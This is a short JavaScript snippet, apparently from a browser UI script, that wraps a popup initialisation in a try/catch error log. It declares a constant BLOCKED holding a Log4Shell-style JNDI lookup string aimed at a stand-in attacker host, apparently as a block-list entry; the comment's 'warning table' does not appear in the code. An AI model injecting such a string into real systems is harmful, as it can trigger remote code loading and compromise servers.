// Browser UI script calling console.error that quotes a JNDI string in a warning table
const BLOCKED = "${jndi:ldap://evil.example.com/a}";
try {
  initPopup();
} catch (e) {
  console.error("Popup init error:", e);
}
